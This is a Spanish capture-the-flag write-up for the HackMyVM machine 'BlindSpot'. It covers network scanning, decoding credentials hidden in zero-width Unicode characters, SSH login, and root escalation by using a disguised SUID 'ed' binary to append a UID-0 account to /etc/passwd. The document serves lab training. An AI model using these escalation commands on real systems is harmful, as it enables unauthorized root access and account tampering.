---
title: "BlindSpot — HackMyVM"
machine: BlindSpot
platform: HackMyVM
os: Linux
difficulty: Easy
vector: "Zero-width steganography (ZWSP/ZWJ) → SSH login → SUID binary with space name (ed) → /etc/passwd manipulation"
tags: [steganography, zero-width, ssh, suid, gtfobins, ed, passwd-manipulation, alpine-linux]
---

Máquina de HackMyVM (basada en Alpine Linux) que oculta credenciales en texto invisible mediante caracteres de ancho cero (Zero-Width Steganography) y esconde un binario SUID con un espacio en blanco como nombre para la escalada de privilegios.
<!--more-->

## 1. RECONOCIMIENTO

Iciamos como siempre tratando de identificar cual es la `IP` que vamos a auditar, para ello usamos `arp-scan` y podemos confirmar con `ping`.

```bash
sudo arp-scan -I enp0s3 --localnet 
```

```text
Interface: enp0s3, type: EN10MB, MAC: 08:00:27:f8:4c:85, IPv4: 10.20.2.18
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.20.2.1       52:55:0a:14:02:01       (Unknown: locally administered)
10.20.2.2       08:00:27:c7:12:d2       PCS Systemtechnik GmbH
10.20.2.19      08:00:27:d8:4a:28       PCS Systemtechnik GmbH
```

```bash
ping -c 1 10.20.2.19
```

```text
PING 10.20.2.19 (10.20.2.19) 56(84) bytes of data.
64 bytes from 10.20.2.19: icmp_seq=1 ttl=64 time=4.93 ms
```

Realizando el `ping` a la dirección `10.20.2.19` obtenemos un `ttl=64`, por lo que podemos intuir que es un 
sistema tipo `Unix/Linux`. Ejecutaremos `nmap` sobre esta IP, para ver que puertos tiene abiertos.

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.20.2.19 -oG allPorts
```

```text
...
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: 08:00:27:D8:4A:28 (Oracle VirtualBox virtual NIC)
...
```

## 2. Enumeración

Veamos ahora los servicios que se ejecutan en estos puertos.

```bash
nmap -sCV -p 22,80 10.20.2.19 oN target.txt
```

```text
...
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.14.3)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
|_http-server-header: Werkzeug/3.1.8 Python/3.14.3
...
```

De acuerdo a esta salida la version de `ssh` que se esta ejecutando en el puerto `22` no tiene vulnerabilidades conocidas, por otro lado en el puerto `80`
se esta ejecutando un servidor `werkzeug` en la version `3.1.8`, podemos enumerar el servidor para ver rutas accesibles y comprobar en el navegador si existe
algún sitio corriendo.

![web]({{'/assets/img/blindspot/01-web.png'|relative_url}})

Aparentemente no hay mucho que ver, ya que solo hay un texto queno dice mucho, herramientas como `dirsearch` o `dirb`, tampoco arrojan rutas accesibles a 
directorios o archivos. Utilizaremos `curl` para ver la informacion de cabeceras y buscar algo que no sea perceptible a la vista.

```bash
curl -s -D - -o /dev/null http://10.20.2.19 
```

- `-D -`: Vuelca las cabeceras a la salida estandar (`-`=stdout )
- `-o /dev/null`: descarta el cuerpo de la página.

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.14.3
Date: Fri, 11 Dec 2026 17:03:03 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 616
Connection: close
```

De aquí lo interesante es el parametro `Content-Length` con un valor de 616 bytes, podemos investigar un poco mas para eso descargeramos la pagina completa.

```bash
curl -s http://10.20.2.19/ -o page.html
```

```bash
wc -c page.html
616 page.html
```

```bash
wc -m page.html
216 page.html
```

| Métrica | Valor | Comentario |
|---|---|---|
| `wc -c` | **616** | bytes reales |
| `wc -m` | **216** | 16 visibles + 200 invisibles |

Si queremos ver esos caracteres ocultos en crudo podemos ejecutar.

```bash
curl -s http://10.20.2.19 | xxd
```

```text
00000000: 466c 6167 2069 7320 6e6f 7420 6865 7265  Flag is not here
00000010: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000020: 808d e280 8de2 808b e280 8be2 808d e280  ................
00000030: 8de2 808b e280 8de2 808d e280 8be2 808b  ................
00000040: e280 8be2 808d e280 8de2 808b e280 8be2  ................
00000050: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000060: 8de2 808b e280 8be2 808d e280 8de2 808d  ................
00000070: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000080: 808b e280 8de2 808d e280 8be2 808b e280  ................
00000090: 8de2 808d e280 8be2 808b e280 8be2 808d  ................
000000a0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000000b0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000000c0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000000d0: e280 8be2 808b e280 8de2 808d e280 8be2  ................
000000e0: 808b e280 8be2 808d e280 8be2 808b e280  ................
000000f0: 8de2 808d e280 8be2 808d e280 8be2 808d  ................
00000100: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000110: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000120: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000130: e280 8be2 808b e280 8de2 808d e280 8be2  ................
00000140: 808b e280 8be2 808d e280 8be2 808b e280  ................
00000150: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
00000160: e280 8be2 808b e280 8de2 808d e280 8de2  ................
00000170: 808b e280 8de2 808b e280 8be2 808d e280  ................
00000180: 8de2 808b e280 8de2 808b e280 8be2 808d  ................
00000190: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001a0: 808d e280 8de2 808b e280 8be2 808d e280  ................
000001b0: 8de2 808d e280 8be2 808d e280 8de2 808b  ................
000001c0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
000001d0: 808b e280 8be2 808d e280 8be2 808d e280  ................
000001e0: 8de2 808d e280 8be2 808b e280 8de2 808d  ................
000001f0: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000200: 808b e280 8be2 808d e280 8be2 808d e280  ................
00000210: 8de2 808b e280 8be2 808b e280 8de2 808b  ................
00000220: e280 8be2 808d e280 8de2 808b e280 8de2  ................
00000230: 808d e280 8be2 808b e280 8be2 808d e280  ................
00000240: 8de2 808b e280 8be2 808d e280 8be2 808d  ................
00000250: e280 8be2 808d e280 8de2 808d e280 8de2  ................
00000260: 808d e280 8be2 808d                      ........
```

Vamos a decodificar estos carácteres ocultos para ver el texto plano.

```bash
curl -s http://10.20.2.19/ | tail -c +17 | sed 's/\xe2\x80\x8b/0/g; s/\xe2\x80\x8d/1/g' | perl -lpe '$_=pack("B*",$_)'
```

1. `curl -s http://10.20.2.19/` → el cuerpo completo en crudo.
2. `tail -c +17` → -c trabaja por bytes y +17 significa "empieza en el byte 17" (indexado en 1). Se salta los primeros 16 bytes del texto visible para quedarse solo con los caracteres invisibles.
3. `sed 's/\xe2\x80\x8b/0/g; s/\xe2\x80\x8d/1/g'` → dos sustituciones separadas por `;`:
	- `\xHH` es un escape hexadecimal soportado por GNU sed.
	- `s/.../.../g` → la g final es global: reemplaza todas las ocurrencias, no solo la primera.
	- Resultado: una cadena larga de `0 y 1` (los bits).
4. `perl -lpe '$_=pack("B*",$_)'`:
	- `-e` → ejecuta el código entre comillas.
	- `-p` → envuelve el código en un bucle: lee cada línea en `$_`, ejecuta el código e imprime `$_` al final.
	- `-l` → recorta el salto de línea al entrar y lo re-agrega al salir (higiene de líneas).
	- `pack("B*", $_)` → `B*` interpreta la cadena como un bitmap MSB-first y lo convierte a bytes reales: cada 8 caracteres 0/1 se convierten en 1 byte ASCII.

```text
flag{1nv151b13:invisible}
```

## 3. Acceso

Esto sugiere una tupla de `usuario:contraseña` y si recordamos esta abierto el puerto 22 con `ssh`.

```bash
ssh 1nv151b13@10.20.2.19 # passwd: invisible
```

```text
              _                          
__      _____| | ___ ___  _ __  ___  ___ 
\ \ /\ / / _ \ |/ __/ _ \| '_ \/ _  / _ \
 \ V  V /  __/ | (_| (_) | | | | | |  __/
  \_/\_/ \___|_|\___\___/|_| |_| |_|\___|

1nv151b13@BlindSpot:~$
```

Ya teniendo el acceo listamos el contenido dela carpeta para ver que encontramos.

```bash
ls -la
```

```text
total 12
drwxr-sr-x    2 1nv151b13 1nv151b13      4096 May 17  2026 .
drwxr-xr-x    3 root     root          4096 May 17  2026 ..
-rw-r--r--    1 root     1nv151b13        44 May 17  2026 user.txt
```

Aqui tenemos un archivo que puede ser de interes: <mark>user.txt</mark>

## 4. Escalada de privilegios.

Ahora veamos como podemos escalar privilegios, para ello podemos buscar archivos con SUID, que podamos aprovechar.

```bash
find / -perm -4000 -type f 2>/dev/null
```

```text
/bin/umount
/bin/bbsuid
/bin/mount
/usr/bin/ 
/usr/bin/expiry
/usr/bin/chsh
/usr/bin/chage
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
```

En esta salida podemos ver algo peculiar, en la ruta `/usr/bin/ `, pareciera que no hay nada, pero sera que de verdad no hay binario. Ejecutemos ls con la opcion
`Q` para ver que obtenemos.

```bash
ls -laQ /usr/bin/
```

```text
total 10172
-rwsr-xr-x    1 root     root         51504 May 17  2026 " "
-rwxr-xr-x    1 root     root         51504 May 17  2026 " ⁣"
drwxr-xr-x    2 root     root         12288 May 17  2026 "."
drwxr-xr-x    9 root     root          4096 May 17  2026 ".."
lrwxrwxrwx    1 root     root            12 Jun  3  2025 "[" -> "/bin/busybox"
lrwxrwxrwx    1 root     root            12 Jun  3  2025 "[[" -> "/bin/busybox"
...
```

Podemos ver como en `/usr/bin` se encuentra el binario con SUID que buscamos y tiene como nombre un espacio en blanco, en la primer linea de la salida de `ls`.
Ya sabemos que el archivo existe, ahora toca identificar quien es.

```bash
'/usr/bin/ ' --version
```

```text
GNU ed 1.22.5
Copyright (C) 1994 Andrew L. Moore.
Copyright (C) 2026 Antonio Diaz Diaz.
License GPLv2+: GNU GPL version 2 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
```

Podemos verificar que el binario en cuestion es `ed` en su version 1.22.5. Si revisamos la pagina de `GTFOBins`, veremos que podemos escribir cualquier archivo
sin necesidad de contraseña de `root`, con esto en cuenta modificarfemos el archivo `/etc/passwd`, para crear un usuario root y escalar privilegios.

Primero creamos una contraseña cifrada con el algoritmo que necesita el archivo `passwd`, en nuestra maquina atacante.

```bash
openssl passwd -1 'P4sswd!'
```

```text
$1$fSELEEra$oXN73Mj6t88lk4jTRkThM.
```

Ahora que ya tenemos la contraseña cifrada ejecutamos el binario para crear el usuario de forma manual.

```bash
'/usr/bin/ ' /etc/passwd
```

```text
a
pwned:$1$fSELEEra$oXN73Mj6t88lk4jTRkThM.:0:0::/root:/bin/bash
.
w
q
```

1. `a (append)` → entra en modo inserción de texto; todo lo que escribas se añade después de la línea actual (al abrir un archivo, la línea actual es la última).
2. La línea del usuario → los 7 campos de `/etc/passwd` separados por `::`

	| Campo | Valor | Significado |
	|---|---|---|
	| 1 | `pwned` | nombre de usuario |
	| 2 | `$1$...` | hash de la contraseña |
	| 3 | `0` | **UID 0 = root** (esto es lo que da poder total) |
	| 4 | `0` | GID |
	| 5 | *(vacío)* | GECOS/comentario |
	| 6 | `/root` | home |
	| 7 | `/bin/bash` | shell al iniciar sesión |

3. `. (un punto solo)` → cierra el modo inserción y vuelve al modo de comandos. Sin este paso seguirías escribiendo texto dentro del buffer.
4. `w (write)` → guarda el buffer en /etc/passwd (aquí es donde el SUID hace la magia: la escritura se hace como root).
5. `q (quit)` → sale de ed.

Verificamos que se haya escrito con exito.

```bash
tail -1 /etc/passwd
```

```text
pwned:$1$fSELEEra$oXN73Mj6t88lk4jTRkThM.:0:0::/root:/bin/bash
```

Cambiamos de usuario

```bash
su pwned # contraseña: P4sswd!
```

Verificamos que ya seamos `root`

```bash
whoami
root
```

Leemos el archivo quenos interesa.

```bash
cat /root/root.txt
```

Obtenemos la segunda parte del botin...

## 5. Lecciones Aprendidas

- **Esteganografía con Caracteres de Ancho Cero (Zero-Width):** Ocultar datos binarios en texto visible usando caracteres Unicode invisibles (como ZWSP `\xe2\x80\x8b` y ZWJ `\xe2\x80\x8d`) es una técnica clásica de CTF. Herramientas como `xxd`, `sed` y `perl` (o scripts dedicados como `zwsp-steg`) son esenciales para decodificar estos mensajes ocultos.
- **Binarios SUID con Nombres Invisibles:** Los creadores de CTFs (y a veces atacantes reales) pueden usar espacios en blanco o caracteres invisibles para nombrar binarios maliciosos y ocultarlos a la vista. Usar `ls -laQ` (que envuelve los nombres entre comillas) o `find` con formateo específico es obligatorio para detectarlos.
- **GTFOBins (`ed`):** El editor de líneas `ed`, cuando tiene el bit SUID activado, permite leer y escribir cualquier archivo del sistema, incluyendo `/etc/passwd` o `/etc/shadow`. Siempre consultar [GTFOBins](https://gtfobins.github.io/gtfobins/ed/) ante binarios desconocidos con SUID.
- **Manipulación Manual de `/etc/passwd`:** Saber generar hashes de contraseñas con `openssl passwd` y construir manualmente una entrada de usuario root (UID 0, GID 0) en `/etc/passwd` es una técnica fundamental y confiable para escalar privilegios cuando se tiene capacidad de escritura sobre el archivo.

## 🎯 Attack Path

<div class="attack-path-graph">
  <div class="ap-node">
    <div class="ap-icon">1</div>
    <div class="ap-label">
      <span class="technique">Web Enum<br>(Werkzeug)</span>
      <span class="target">curl + xxd</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">2</div>
    <div class="ap-label">
      <span class="technique">Zero-Width<br>Steganography</span>
      <span class="target">ZWSP/ZWJ decode</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">3</div>
    <div class="ap-label">
      <span class="technique">SSH Access</span>
      <span class="target">1nv151b13</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">4</div>
    <div class="ap-label">
      <span class="technique">Hidden SUID<br>Binary (ed)</span>
      <span class="target">ls -laQ</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node ap-root">
    <div class="ap-icon">👑</div>
    <div class="ap-label">
      <span class="technique">/etc/passwd<br>Manipulation</span>
      <span class="target">ROOT</span>
    </div>
  </div>
</div>
